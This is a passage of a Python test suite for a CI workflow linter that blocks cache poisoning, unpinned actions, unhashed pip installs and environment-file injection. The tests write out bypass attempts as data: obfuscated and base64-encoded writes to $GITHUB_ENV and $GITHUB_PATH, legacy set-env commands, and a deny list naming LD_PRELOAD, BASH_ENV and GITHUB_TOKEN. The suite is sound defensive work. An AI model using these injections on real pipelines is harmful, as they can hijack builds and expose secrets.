                self.cache_step(uses=uses)
                self.assertEqual(len(self.refusals()), 1, self.fx.errors())

    def test_rust_cache_inside_local_composite_is_refused(self) -> None:
        self.fx.composite("c", "runs:\n  using: composite\n  steps:\n    - uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0\n")
        self.fx.workflow("ci.yml", _ci("steps:\n  - uses: ./.github/actions/c\n"))
        (e,) = self.refusals()
        self.assertIn("./.github/actions/c/action.yml", e)

    def test_live_workflows_all_save_main_only(self) -> None:
        errors: list[str] = []
        check_workflow_steps(_load(os.path.dirname(HERE), errors), errors)
        self.assertFalse([e for e in errors if "rust-cache" in e], errors)


class TestCacheWritersSaveMainOnly(unittest.TestCase):
    """Check 6: every step running a `CACHE_WRITERS` action saves only on
    `main` — an input pinned to the main-only expression, a caching input
    absent, or an `if:` conjoining `github.ref == 'refs/heads/main'` — and
    a subpath of a listed repo no row models is refused."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.fx = WorkflowFixture(self._tmpdir.name)

    def step(self, uses: str, with_: str | None = None, if_: str | None = None) -> None:
        step = f"steps:\n  - uses: {uses}@{_SHA40}\n"
        if if_ is not None:
            step += f"    if: {if_}\n"
        if with_ is not None:
            step += "    with:\n" + textwrap.indent(with_, "      ")
        self.fx.workflow("ci.yml", _served(_ci(step)))

    def refusals(self) -> list[str]:
        return [
            e
            for e in self.fx.errors()
            if "only main writes the cache" in e or "no ref writes the cache" in e or "no `CACHE_WRITERS` row" in e
        ]

    def assertOneRefusal(self) -> None:
        self.assertEqual(len(self.refusals()), 1, self.fx.errors())

    def test_freebsd_vm_never_caches(self) -> None:
        self.step("vmactions/freebsd-vm", 'disable-cache: "true"\n')
        self.assertEqual(self.fx.errors(), [])
        for with_ in (
            None,
            "run: x\n",
            "disable-cache: true\n",
            'disable-cache: "false"\n',
            "disable-cache: ${{ github.ref != 'refs/heads/main' }}\n",
            "disable-cache: ${{ github.ref == 'refs/heads/main' }}\n",
        ):
            with self.subTest(with_=with_):
                self.step("vmactions/freebsd-vm", with_)
                self.assertOneRefusal()

    def test_combined_and_save_need_the_main_conjunct(self) -> None:
        for uses in ("actions/cache", "actions/cache/save", "Actions/Cache/SAVE"):
            for if_ in (_MAIN, f"${{{{ {_MAIN} }}}}", f"{_MAIN} && steps.c.outputs.cache-hit != 'true'"):
                with self.subTest(uses=uses, if_=if_):
                    self.step(uses, if_=if_)
                    self.assertEqual(self.fx.errors(), [])
            for if_ in (
                None,
                "steps.c.outputs.cache-hit != 'true'",
                f"{_MAIN} || steps.c.outputs.x != 'false'",
                "github.ref != 'refs/heads/main'",
                "github.ref == 'refs/heads/dev'",
                "${{ 'refs/heads/main' == github.ref }}",
                f'"${{{{ {_MAIN} }}}} "',
            ):
                with self.subTest(uses=uses, if_=if_):
                    self.step(uses, if_=if_)
                    self.assertOneRefusal()

    def test_restore_runs_anywhere(self) -> None:
        self.step("actions/cache/restore", "path: x\nkey: k\n")
        self.assertEqual(self.fx.errors(), [])

    def test_unmodelled_subpath_of_a_listed_repo_is_refused(self) -> None:
        for uses in ("actions/cache/other", "actions/cache/save/inner"):
            with self.subTest(uses=uses):
                self.step(uses, if_=_MAIN)
                (e,) = self.refusals()
                self.assertIn("no `CACHE_WRITERS` row models", e)

    def test_setup_node_package_manager_cache_off(self) -> None:
        self.step("actions/setup-node", "package-manager-cache: \"false\"\n")
        self.assertEqual(self.fx.errors(), [])
        for with_ in (None, "package-manager-cache: true\n", "package-manager-cache: false\n",
                      "package-manager-cache: \"false\"\ncache: npm\n"):
            with self.subTest(with_=with_):
                self.step("actions/setup-node", with_)
                self.assertOneRefusal()

    def test_setup_python_passes_no_cache(self) -> None:
        self.step("actions/setup-python", "python-version: '3.12'\n")
        self.assertEqual(self.fx.errors(), [])
        self.step("actions/setup-python", "cache: pip\n")
        self.assertOneRefusal()

    def test_cache_save_inside_local_composite_is_refused(self) -> None:
        self.fx.composite("c", f"runs:\n  using: composite\n  steps:\n    - uses: actions/cache/save@{_SHA40}\n")
        self.fx.workflow("ci.yml", _ci("steps:\n  - uses: ./.github/actions/c\n"))
        (e,) = self.refusals()
        self.assertIn("./.github/actions/c/action.yml", e)

    def _schedule_only_hits(self, on: str, body: str) -> list[str]:
        self.fx.workflow("ci.yml", _ci(body).replace("on: push\n", f"on: {on}\n"))
        return [e for e in self.fx.errors() if "off the pull-request and merge-queue path: the workflow runs only on" in e]

    def test_save_in_a_schedule_only_workflow_refused(self) -> None:
        saving = (
            f"steps:\n  - uses: actions/cache/save@{_SHA40}\n    if: {_MAIN}\n",
            f"steps:\n  - uses: actions/cache@{_SHA40}\n    if: {_MAIN}\n",
            f"steps:\n  - uses: Swatinem/rust-cache@{_SHA40}\n    with:\n      save-if: ${{{{ {_MAIN} }}}}\n",
            "steps:\n  - uses: ./.github/actions/c\n",
        )
        self.fx.composite("c", f"runs:\n  using: composite\n  steps:\n    - uses: actions/cache/save@{_SHA40}\n      if: {_MAIN}\n")
        for on in (
            "schedule",
            "workflow_dispatch",
            "push",
            "[schedule, push]",
            "[schedule, workflow_dispatch]",
            "{schedule: [{cron: '0 0 * * *'}]}",
        ):
            for body in saving:
                with self.subTest(on=on, body=body):
                    self.assertEqual(len(self._schedule_only_hits(on, body)), 1, self.fx.errors())
        # One pull-request or merge-queue trigger and the cache serves those runs.
        for on in ("[schedule, push, pull_request]", "[schedule, workflow_dispatch, merge_group]", "[workflow_dispatch, pull_request]"):
            for body in saving:
                with self.subTest(on=on, body=body):
                    self.assertEqual(self._schedule_only_hits(on, body), [])
                    self.assertEqual(self.fx.errors(), [])
        # A restore saves nothing.
        restore = f"steps:\n  - uses: actions/cache/restore@{_SHA40}\n"
        self.assertEqual(self._schedule_only_hits("schedule", restore), [])
        self.assertEqual(self.fx.errors(), [])

    def test_schedule_only_caller_turns_off_a_composite_cache(self) -> None:
        self.fx.composite(
            "c",
            "inputs:\n  dep:\n    required: true\nruns:\n  using: composite\n  steps:\n"
            f"    - if: inputs.dep == 'true'\n      uses: Swatinem/rust-cache@{_SHA40}\n"
            f"      with:\n        save-if: ${{{{ {_MAIN} }}}}\n",
        )
        call = "steps:\n  - uses: ./.github/actions/c\n"
        self.assertEqual(self._schedule_only_hits("schedule", call + '    with:\n      dep: "false"\n'), [])
        self.assertEqual(self.fx.errors(), [])
        # Passing "true", omitting the input, or passing a non-string runs the save.
        for with_ in ('    with:\n      dep: "true"\n', "", "    with:\n      dep: false\n", '    with:\n      other: "false"\n'):
            with self.subTest(with_=with_):
                self.assertEqual(len(self._schedule_only_hits("schedule", call + with_)), 1, self.fx.errors())
        # Any `if:` but the exact `inputs.<name> == 'true'` shape is assumed to run.
        for cond in ("inputs.dep != 'false'", "inputs.dep == 'true' || true", "${{ inputs.dep == 'true' }}"):
            with self.subTest(cond=cond):
                self.fx.composite(
                    "c",
                    "inputs:\n  dep:\n    required: true\nruns:\n  using: composite\n  steps:\n"
                    f'    - if: "{cond}"\n      uses: Swatinem/rust-cache@{_SHA40}\n'
                    f"      with:\n        save-if: ${{{{ {_MAIN} }}}}\n",
                )
                self.assertEqual(len(self._schedule_only_hits("schedule", call + '    with:\n      dep: "false"\n')), 1)

    def test_save_under_a_default_ref_trigger_refused(self) -> None:
        saving = (
            f"steps:\n  - uses: actions/cache/save@{_SHA40}\n    if: {_MAIN}\n",
            f"steps:\n  - uses: Swatinem/rust-cache@{_SHA40}\n    with:\n      save-if: ${{{{ {_MAIN} }}}}\n",
            "steps:\n  - uses: ./.github/actions/c\n",
        )
        self.fx.composite("c", "runs:\n  using: composite\n  steps:\n    - uses: ./.github/actions/d\n")
        self.fx.composite("d", f"runs:\n  using: composite\n  steps:\n    - uses: actions/cache/save@{_SHA40}\n      if: {_MAIN}\n")
        for on in ("pull_request_target", "workflow_run", "[push, issue_comment]", "7"):
            for body in saving:
                with self.subTest(on=on, body=body):
                    self.fx.workflow("ci.yml", _ci(body).replace("on: push\n", f"on: {on}\n"))
                    hits = [e for e in self.fx.errors() if "the workflow also runs on" in e]
                    self.assertEqual(len(hits), 1, self.fx.errors())
        # The FreeBSD VM step caches on no ref, so it saves nothing a foreign trigger could poison.
        vm = f'steps:\n  - uses: vmactions/freebsd-vm@{_SHA40}\n    with:\n      disable-cache: "true"\n'
        self.fx.workflow("ci.yml", _ci(vm).replace("on: push\n", "on: pull_request_target\n"))
        self.assertEqual([e for e in self.fx.errors() if "the workflow also runs on" in e], [])
        for on in ("[push, pull_request]", "[pull_request, merge_group, schedule, workflow_dispatch, release]"):
            for body in saving:
                with self.subTest(on=on, body=body):
                    self.fx.workflow("ci.yml", _ci(body).replace("on: push\n", f"on: {on}\n"))
                    self.assertEqual(self.fx.errors(), [])

    def test_non_saving_step_under_a_default_ref_trigger_passes(self) -> None:
        for body in (
            f"steps:\n  - uses: actions/cache/restore@{_SHA40}\n    with:\n      path: x\n      key: k\n",
            f"steps:\n  - uses: actions/setup-python@{_SHA40}\n",
            f"steps:\n  - uses: actions/setup-node@{_SHA40}\n    with:\n      package-manager-cache: \"false\"\n",
        ):
            with self.subTest(body=body):
                self.fx.workflow("ci.yml", _ci(body).replace("on: push\n", "on: pull_request_target\n"))
                self.assertEqual(self.fx.errors(), [])

    _OFF_PATH = "saves a cache off the pull-request and merge-queue path"

    def _off_path_hits(
        self,
        job_if: object = None,
        *,
        needs: str = "[changes]",
        outputs: dict[str, str] | None = None,
        extra_jobs: str = "",
    ) -> list[str]:
        """The off-path refusals of a saving job `clippy` that needs `needs`,
        beside a `changes` job declaring `outputs` (default: every phase
        output at its exact text) plus `release_only`."""
        declared = dict(shared_mod.PHASE_OUTPUTS) if outputs is None else outputs
        declared.setdefault("release_only", "${{ steps.c.outputs.release_only }}")
        out = "".join(f"      {k}: {json.dumps(v)}\n" for k, v in declared.items())
        if_ = "" if job_if is None else f"    if: {json.dumps(job_if)}\n"
        self.fx.workflow(
            "w.yml",
            "name: w\non: [pull_request, merge_group, push]\njobs:\n"
            "  changes:\n    runs-on: ubuntu-latest\n    outputs:\n" + out
            + '    steps:\n      - id: c\n        run: "true"\n'
            + extra_jobs
            + f"  clippy:\n    needs: {needs}\n" + if_
            + "    runs-on: ubuntu-latest\n"
            + f"    steps:\n      - uses: actions/cache/save@{_SHA40}\n        if: {_MAIN}\n",
        )
        return [e for e in self.fx.errors() if self._OFF_PATH in e]

    def test_a_job_that_may_run_on_a_served_event_saves(self) -> None:
        for job_if in (
            None,
            True,
            "needs.changes.outputs.cheap == 'true'",
            "${{ needs.changes.outputs.tests == 'true' }}",
            "github.event_name == 'merge_group'",
            "github.event_name != 'push'",
            "needs.changes.outputs.release_only != 'true'",
            "needs.changes.outputs.cheap == 'true' && needs.changes.outputs.release_only != 'true'",
            "needs.changes.outputs.post_merge == 'true' || needs.changes.outputs.tests == 'true'",
            "!(github.event_name == 'push')",
            "success()",
        ):
            with self.subTest(job_if=job_if):
                self.assertEqual(self._off_path_hits(job_if), [], self.fx.errors())

    def test_a_job_that_runs_on_no_served_event_is_refused(self) -> None:
        for job_if in (
            False,
            "needs.changes.outputs.post_merge == 'true'",
            "github.event_name == 'push'",
            "github.event_name == 'schedule' && needs.changes.outputs.cheap == 'true'",
            "needs.changes.outputs.tests == 'true' && github.event_name == 'pull_request'",
            "needs.changes.outputs.tests != 'true' && needs.changes.outputs.cheap != 'true'",
        ):
            with self.subTest(job_if=job_if):
                (hit,) = self._off_path_hits(job_if)
                self.assertIn("the job runs on neither merge_group nor pull_request", hit)

    def test_a_job_condition_this_check_cannot_decide_is_refused(self) -> None:
        cases = (
            ("runner.os == 'Linux'", "does not resolve"),
            ("hashFiles('x') != ''", "outside what this check evaluates"),
            ("needs.changes.outputs.missing == 'true'", "does not declare"),
            ("'merge_group' == github.event_name", "outside what this check evaluates"),
            ("github.event_name == 1", "outside what this check evaluates"),
            ("github.event_name ==", "cannot be decided"),
            (7, "is not a string"),
        )
        for job_if, why in cases:
            with self.subTest(job_if=job_if):
                (hit,) = self._off_path_hits(job_if)
                self.assertIn("cannot be decided", hit)
                self.assertIn(why, hit)

    def test_a_phase_output_whose_text_drifted_is_refused(self) -> None:
        drifted = dict(shared_mod.PHASE_OUTPUTS)
        drifted["tests"] = "${{ 'true' }}"
        (hit,) = self._off_path_hits("needs.changes.outputs.tests == 'true'", outputs=drifted)
        self.assertIn("whose `changes` text is not", hit)

    def test_a_need_that_runs_on_no_served_event_skips_the_saver(self) -> None:
        gate = (
            "  gate:\n    needs: [changes]\n    if: \"needs.changes.outputs.post_merge == 'true'\"\n"
            '    runs-on: ubuntu-latest\n    steps:\n      - run: "true"\n'
        )
        (hit,) = self._off_path_hits(needs="[changes, gate]", extra_jobs=gate)
        self.assertIn("the job runs on neither", hit)
        # A status function that ignores a skipped need keeps the saver on the path.
        for job_if in ("always()", "!cancelled()", "always() && needs.changes.outputs.cheap == 'true'"):
            with self.subTest(job_if=job_if):
                self.assertEqual(self._off_path_hits(job_if, needs="[changes, gate]", extra_jobs=gate), [])
        # `success()` is the implicit gate: a skipped need still skips the job.
        (hit,) = self._off_path_hits("success()", needs="[changes, gate]", extra_jobs=gate)
        self.assertIn("the job runs on neither", hit)

    def test_an_undefined_or_cyclic_need_is_refused(self) -> None:
        # The loader refuses an undefined need before this check reads it.
        self._off_path_hits(needs="[changes, nowhere]")
        self.assertTrue(any("NEEDS_UNKNOWN" in e for e in self.fx.errors()), self.fx.errors())
        loop = '  gate:\n    needs: [clippy]\n    runs-on: ubuntu-latest\n    steps:\n      - run: "true"\n'
        (hit,) = self._off_path_hits(needs="[changes, gate]", extra_jobs=loop)
        self.assertIn("cycles through", hit)

    def test_live_workflows_all_save_main_only(self) -> None:
        errors: list[str] = []
        check_workflow_steps(_load(os.path.dirname(HERE), errors), errors)
        self.assertFalse([e for e in errors if "writes the cache" in e or "off the pull-request" in e or "CACHE_WRITERS" in e], errors)


class TestPinnedInputsAndEnvFileWrites(unittest.TestCase):
    """Check 7: CI inputs pinned by content, env-file writes only through the helper."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.fx = WorkflowFixture(self._tmpdir.name)

    def assertRefused(self, *needles: str) -> list[str]:
        errors = self.fx.errors()
        self.assertTrue(any(all(n in e for n in needles) for e in errors), errors)
        return errors

    def ci(self, job_body: str, **kw: str) -> None:
        self.fx.workflow("ci.yml", _ci(job_body, **kw))

    def allowlist(self, content: str) -> None:
        _write(os.path.join(self.fx.root, "ci", "github-env-allowlist.txt"), content)

    # ---- env-file writes: every bypass of a name-matching scan ----------

    def test_env_file_write_bypasses_are_refused(self) -> None:
        cases = {
            "adjacent-quote concat": 'echo "RUSTC_""WRAPPER=x" >> "$GITHUB_ENV"',
            "variable indirection": 'W=RUSTC_WRAPPER; echo "$W=x" >> "$GITHUB_ENV"',
            "base64 payload": "echo UlVTVENfV1JBUFBFUj14 | base64 -d >> $GITHUB_ENV",
            "path file": 'echo /tmp/evil >> "$GITHUB_PATH"',
            "lower-case name": 'echo "A=b" >> "$github_env"',
            "braced name": 'echo "A=b" >> "${GITHUB_ENV}"',
            "runner command file": "echo A=b >> /home/runner/work/_temp/_runner_file_commands/set_env_1",
            "legacy set-env": 'echo "::set-env name=A::b"',
            "legacy add-path": 'echo "::add-path::/tmp/evil"',
        }
        for name, run in cases.items():
            with self.subTest(name):
                self.ci(f"steps:\n  - name: W\n    run: {run!r}\n")
                self.assertRefused("step 'W' run:", "written only through")

    def test_env_file_benign_allowlisted_key_value_is_still_refused_raw(self) -> None:
        self.ci("steps:\n  - name: W\n    run: echo \"CI_JOB_BIN_NAME=ipe\" >> \"$GITHUB_ENV\"\n")
        self.assertRefused("step 'W' run:", "'GITHUB_ENV'")

    def test_legacy_command_switch_in_env_is_refused(self) -> None:
        self.ci("env:\n  ACTIONS_ALLOW_UNSECURE_COMMANDS: 'true'\nsteps:\n  - run: cargo build\n")
        self.assertRefused("env.ACTIONS_ALLOW_UNSECURE_COMMANDS", "written only through")

    def test_env_file_name_in_with_and_shell_is_refused(self) -> None:
        self.ci(f"steps:\n  - uses: some/action@{_PINNED_SHA}\n    with:\n      target: $GITHUB_ENV\n")
        self.assertRefused("with.target", "written only through")
        self.ci("steps:\n  - name: S\n    shell: bash --rcfile $GITHUB_ENV {0}\n    run: x\n")
        self.assertRefused("step 'S' shell:", "written only through")

    def test_env_file_write_inside_local_composite_is_refused(self) -> None:
        self.fx.composite(
            "w", "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo A=b >> $GITHUB_ENV\n"
        )
        self.ci("steps:\n  - uses: ./.github/actions/w\n")
        self.assertRefused("./.github/actions/w/action.yml", "written only through")

    # ---- runner command files: every spelling, every string scalar -------

    def test_runner_file_spellings_are_refused(self) -> None:
        cases = {
            "github.env expression": "echo x >> ${{ github.env }}",
            "github.path expression": "echo /tmp >> ${{ github.path }}",
            "upper-case context": "echo x >> ${{ GITHUB.ENV }}",
            "spaced access": "echo x >> ${{ github . env }}",
            "bracket index": "echo x >> ${{ github['env'] }}",
            "assembled index": "echo x >> ${{ github[format('{0}', 'env')] }}",
            "whole context": "echo '${{ toJSON(github) }}'",
            "filter": "echo '${{ github.* }}'",
            "whole env context": "echo '${{ toJSON(env) }}'",
            "env context name": "echo x >> ${{ env.GITHUB_ENV }}",
            "state file": 'echo a=b >> "$GITHUB_STATE"',
            "state property": "echo a=b >> ${{ github.state }}",
            "output property": "echo a=b >> ${{ github.output }}",
            "summary property": "echo a=b >> ${{ github.step_summary }}",
            "output rewritten": 'echo a=b >> "${GITHUB_OUTPUT/OUTPUT/ENV}"',
            "output reassigned": 'GITHUB_OUTPUT=$GITHUB_ENV; echo a=b >> "$GITHUB_OUTPUT"',
            "output overwritten": 'echo a=b > "$GITHUB_OUTPUT"',
            "output suffix": 'echo a=b >> "$GITHUB_OUTPUTX"',
            "lower-case output": 'echo a=b >> "$github_output"',
            "pwsh output other param": "Set-Content -Path $env:GITHUB_OUTPUT a=b",
            "legacy save-state": 'echo "::save-state name=a::b"',
            "legacy set-output": 'echo "::set-output name=a::b"',
            "state command file": "echo a >> /x/_temp/_runner_file_commands/save_state_1",
        }
        for name, run in cases.items():
            with self.subTest(name):
                self.ci(f"steps:\n  - name: W\n    run: {run!r}\n")
                self.assertRefused("step 'W' run:", "written only")

    def test_runner_file_spelling_in_if_is_refused(self) -> None:
        for cond in ("github.env != ''", "${{ github.path }}", "GITHUB['ENV']", "toJSON(github)"):
            with self.subTest(cond=cond):
                self.ci(f"steps:\n  - name: W\n    if: {cond!r}\n    run: x\n")
                self.assertRefused("step 'W' if:", "written only")

    def test_runner_file_spelling_in_any_string_scalar_is_refused(self) -> None:
        for name, body, needle in (
            ("step name", "steps:\n  - name: '${{ github.env }}'\n    run: x\n", "name:"),
            ("nested with", f"steps:\n  - uses: a/b@{_PINNED_SHA}\n    with:\n      c: ${{{{ github.path }}}}\n",
             "with.c"),
            ("with key", f"steps:\n  - uses: a/b@{_PINNED_SHA}\n    with:\n      GITHUB_ENV: x\n", "with.GITHUB_ENV"),
            ("step env key", "steps:\n  - env:\n      GITHUB_OUTPUT: /x\n    run: x\n", "env.GITHUB_OUTPUT"),
            ("step env value", "steps:\n  - env:\n      A: ${{ github.env }}\n    run: x\n", "env.A"),
            ("job matrix", "strategy:\n  matrix:\n    f: ['${{ github.env }}']\nsteps:\n  - run: x\n",
             "strategy.matrix.f[0]"),
            ("job env key", "env:\n  GITHUB_PATH: /x\nsteps:\n  - run: x\n", "env.GITHUB_PATH"),
            ("job if", "if: github.env\nsteps:\n  - run: x\n", "if:"),
        ):
            with self.subTest(name):
                self.ci(body)
                self.assertRefused(needle, "written only")

    def test_runner_file_spelling_at_workflow_level_is_refused(self) -> None:
        self.fx.workflow(
            "ci.yml",
            "name: ci\non:\n  workflow_dispatch:\n    inputs:\n      t:\n        default: '${{ github.env }}'\n"
            "jobs:\n  clippy:\n    runs-on: ubuntu-latest\n    steps:\n      - run: x\n",
        )
        self.assertRefused("ci.yml: workflow-level", "written only")
        self.ci("steps:\n  - run: x\n", top="env:\n  GITHUB_ENV: /x\n")
        self.assertRefused("ci.yml: workflow-level", "env.GITHUB_ENV", "written only")

    def test_runner_file_spelling_in_local_action_metadata_is_refused(self) -> None:
        self.fx.composite(
            "w",
            "inputs:\n  t:\n    default: '${{ github.env }}'\n"
            "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo ok\n",
        )
        self.ci("steps:\n  - uses: ./.github/actions/w\n")
        self.assertRefused("./.github/actions/w/action.yml", "inputs.t.default", "written only")

    def test_helper_call_outside_a_step_run_is_refused(self) -> None:
        call = f"{_HELPER_CALL} CI_JOB_BIN_NAME x"
        for name, body in (
            ("with", f"steps:\n  - uses: a/b@{_PINNED_SHA}\n    with:\n      c: {call!r}\n"),
            ("step env", f"steps:\n  - env:\n      A: {call!r}\n    run: x\n"),
            ("job env", f"env:\n  A: {call!r}\nsteps:\n  - run: x\n"),
            ("step name", f"steps:\n  - name: {call!r}\n    run: x\n"),
        ):
            with self.subTest(name):
                self.ci(body)
                self.assertRefused("outside its one canonical call")

    def test_sanctioned_runner_file_and_context_uses_pass(self) -> None:
        self.ci(
            "steps:\n"
            "  - name: A\n    run: echo \"a=b\" >> \"$GITHUB_OUTPUT\"\n"
            "  - name: B\n    run: echo x >> \"${GITHUB_STEP_SUMMARY}\"\n"
            "  - name: C\n    run: echo x >> $GITHUB_STEP_SUMMARY\n"
            "  - name: D\n    shell: pwsh\n    run: '\"a=b\" | Out-File -FilePath $env:GITHUB_OUTPUT -Append'\n"
            "  - name: E\n    env:\n      WORKSPACE: ${{ github.workspace }}\n      BIN: ${{ env.CI_JOB_BIN_NAME }}\n"
            "    run: cd \"$WORKSPACE\" && echo \"$BIN\"\n"
            "  - name: F\n    if: github.actor != 'github-actions' && github.event_name != 'env'\n    run: x\n"
            "  - name: G\n    run: ls \"$GITHUB_WORKSPACE\" \"${GITHUB_WORKSPACE}/x\"\n"
        )
        self.assertEqual(self.fx.errors(), [])

    def test_github_workspace_write_is_refused(self) -> None:
        for name, body in (
            ("assignment", "steps:\n  - name: W\n    run: GITHUB_WORKSPACE=/x\n"),
            ("reference assignment", "steps:\n  - name: W\n    run: '$GITHUB_WORKSPACE=/x'\n"),
            ("export", "steps:\n  - name: W\n    run: export GITHUB_WORKSPACE\n"),
            ("default expansion", "steps:\n  - name: W\n    run: 'echo ${GITHUB_WORKSPACE:=/x}'\n"),
            ("lower case", "steps:\n  - name: W\n    run: github_workspace=/x\n"),
            ("pwsh", "steps:\n  - name: W\n    shell: pwsh\n    run: \"$env:GITHUB_WORKSPACE = 'x'\"\n"),
            ("step env key", "steps:\n  - name: W\n    env:\n      GITHUB_WORKSPACE: /x\n    run: x\n"),
            ("job env key", "env:\n  GITHUB_WORKSPACE: /x\nsteps:\n  - name: W\n    run: x\n"),
        ):
            with self.subTest(name):
                self.ci(body)
                self.assertRefused("other than as a plain read")

    def test_string_scalar_nesting_past_the_limit_is_refused(self) -> None:
        errors: list[str] = []
        deep: object = "x"
        for _ in range(model.STRING_SCALAR_DEPTH_LIMIT + 1):
            deep = [deep]
        shared_mod._string_scalars({"k": deep}, "loc", errors)
        self.assertTrue(any("nests deeper than" in e for e in errors), errors)
        errors.clear()
        shallow: object = "x"
        for _ in range(model.STRING_SCALAR_DEPTH_LIMIT - 2):
            shallow = [shallow]
        self.assertIn(("k" + "[0]" * (model.STRING_SCALAR_DEPTH_LIMIT - 2), "x", False),
                      shared_mod._string_scalars({"k": shallow}, "loc", errors))
        self.assertEqual(errors, [])

    # ---- the helper: one canonical call, bare allowlisted key ------------

    def test_canonical_helper_call_with_allowlisted_key_passes(self) -> None:
        self.ci(f"steps:\n  - name: W\n    run: 'X=ipe; {_HELPER_CALL} CI_JOB_BIN_NAME \"$X\"'\n")
        self.assertEqual(self.fx.errors(), [])

    def test_helper_call_with_non_allowlisted_key_is_refused(self) -> None:
        self.ci(f"steps:\n  - name: W\n    run: '{_HELPER_CALL} OTHER_KEY x'\n")
        self.assertRefused("step 'W' run:", "'OTHER_KEY'", "not in ci/github-env-allowlist.txt")

    def test_helper_call_outside_canonical_form_is_refused(self) -> None:
        for name, run in {
            "variable key": f'W=CI_JOB_BIN_NAME; {_HELPER_CALL} "$W" x',
            "quoted key": f'{_HELPER_CALL} "CI_JOB_BIN_NAME" x',
            "concatenated key": f"{_HELPER_CALL} CI_JOB_BIN_\"\"NAME x",
            "relative path": "bash .github/ci/github-env.sh CI_JOB_BIN_NAME x",
            "sourced": 'source "$GITHUB_WORKSPACE/.github/ci/github-env.sh" CI_JOB_BIN_NAME x',
            "other interpreter": 'sh "$GITHUB_WORKSPACE/.github/ci/github-env.sh" CI_JOB_BIN_NAME x',
            "copied helper": 'cp .github/ci/github-env.sh /tmp/w.sh',
            "no value": f"{_HELPER_CALL} CI_JOB_BIN_NAME ",
        }.items():
            with self.subTest(name):
                self.ci(f"steps:\n  - name: W\n    run: {run!r}\n")
                self.assertRefused("step 'W' run:", "outside its one canonical call")

    # ---- the allowlist itself --------------------------------------------

    def test_allowlist_refuses_dangerous_keys(self) -> None:
        for key in ("PATH", "RUSTC_WRAPPER", "SCCACHE_DIR", "LD_PRELOAD", "BASH_ENV", "NODE_OPTIONS",
                    "GITHUB_TOKEN", "RUNNER_TEMP", "CARGO_HOME", "lower_case", "A-B"):
            with self.subTest(key=key):
                self.allowlist(f"# header\nCI_JOB_BIN_NAME\n{key}\n")
                self.ci("steps:\n  - run: cargo build\n")
                self.assertRefused("github-env-allowlist.txt:3:", repr(key))

    def test_allowlist_refuses_keys_outside_the_job_shape(self) -> None:
        for key in ("BIN_NAME", "CI_JOB_", "CI_JOB_lower", "ci_job_x", "CI_JOBX", "X_CI_JOB_Y", "CI_JOB_A-B"):
            with self.subTest(key=key):
                self.allowlist(f"CI_JOB_BIN_NAME\n{key}\n")
                self.ci("steps:\n  - run: cargo build\n")
                self.assertRefused("github-env-allowlist.txt:2:", repr(key))

    def test_allowlist_duplicate_key_is_refused(self) -> None:
        self.allowlist("CI_JOB_BIN_NAME\nCI_JOB_BIN_NAME\n")
        self.ci("steps:\n  - run: cargo build\n")
        self.assertRefused("github-env-allowlist.txt:2:", "listed twice")

    def test_missing_allowlist_fails_closed(self) -> None:
        os.remove(os.path.join(self.fx.root, "ci", "github-env-allowlist.txt"))
        self.ci(f"steps:\n  - name: W\n    run: '{_HELPER_CALL} CI_JOB_BIN_NAME x'\n")
        errors = self.assertRefused("github-env-allowlist.txt", "cannot be read")
        self.assertTrue(any("'CI_JOB_BIN_NAME'" in e and "not in" in e for e in errors), errors)

    # ---- `uses:` pinned by content ---------------------------------------

    def test_unpinned_uses_forms_are_refused(self) -> None:
        for uses in (
            "actions/checkout@v7",
            "actions/checkout@main",
            "actions/checkout@3d3c42e",
            "actions/checkout@3D3C42E5AAC5BA805825DA76410C181273BA90B1",
            "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1x",
            "actions/checkout",
            "github/codeql-action/init@v3",
            "docker://alpine:3.20",
            "docker://alpine",
        ):
            with self.subTest(uses=uses):
                self.ci(f"steps:\n  - uses: {uses}\n")
                self.assertRefused(repr(uses), "not pinned by content")

    def test_pinned_uses_forms_pass(self) -> None:
        self.ci(
            f"steps:\n  - uses: actions/checkout@{_PINNED_SHA} # v7\n"
            f"  - uses: github/codeql-action/init@{_PINNED_SHA}\n"
            f"  - uses: docker://alpine@{_DIGEST}\n"
        )
        self.assertEqual(self.fx.errors(), [])

    def test_non_string_uses_is_refused(self) -> None:
        self.ci("steps:\n  - uses: [actions/checkout]\n")
        self.assertRefused("uses:", "a string")

    def test_unpinned_uses_inside_local_composite_is_refused(self) -> None:
        self.fx.composite("w", "runs:\n  using: composite\n  steps:\n    - uses: actions/checkout@v7\n")
        self.ci("steps:\n  - uses: ./.github/actions/w\n")
        self.assertRefused("./.github/actions/w/action.yml", "not pinned by content")

    def test_unpinned_job_images_are_refused(self) -> None:
        for body, needle in (
            ("container: rust:1\n", "job 'clippy' container image 'rust:1'"),
            ("container:\n  image: rust:1\n", "job 'clippy' container image 'rust:1'"),
            ("services:\n  db:\n    image: postgres:16\n", "service 'db' image 'postgres:16'"),
        ):
            with self.subTest(body=body):
                self.ci(body + "steps:\n  - run: cargo build\n")
                self.assertRefused(needle, "not pinned by sha256 digest")

    def test_digest_pinned_job_images_pass(self) -> None:
        self.ci(
            f"container:\n  image: rust@{_DIGEST}\n"
            f"services:\n  db:\n    image: postgres@{_DIGEST}\n"
            "steps:\n  - run: cargo build\n"
        )
        self.assertEqual(self.fx.errors(), [])

    # ---- pip: only the hash-checked shape --------------------------------

    def test_unhashed_pip_installs_are_refused(self) -> None:
        for run in (
            "pip install pyyaml",
            "python3 -m pip install --quiet pyyaml==6.0.3",
            "pip install -r .github/ci/requirements.txt",
            "pip install --require-hashes -r .github/ci/requirements.txt",
            "pip install --require-hashes --only-binary :all: -r r.txt pyyaml",
            "pip install --require-hashes --only-binary :all: --index-url https://x -r r.txt",
            "pip install --require-hashes --only-binary :all: -r r.txt --no-deps -e .",
            "PIP3 install pyyaml",
            "/usr/bin/pip3.12 install pyyaml",
            "cd x && pip install pyyaml",
            "pip3 --quiet install pyyaml",
            "pipx install pyyaml",
            "easy_install pyyaml",
        ):
            with self.subTest(run=run):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertRefused("step 'P' run:")

    def test_pip_install_across_line_continuation_is_refused(self) -> None:
        self.ci("steps:\n  - name: P\n    run: |\n      pip \\\n        install pyyaml\n")
        self.assertRefused("step 'P' run:", "outside the hash-checked shape")

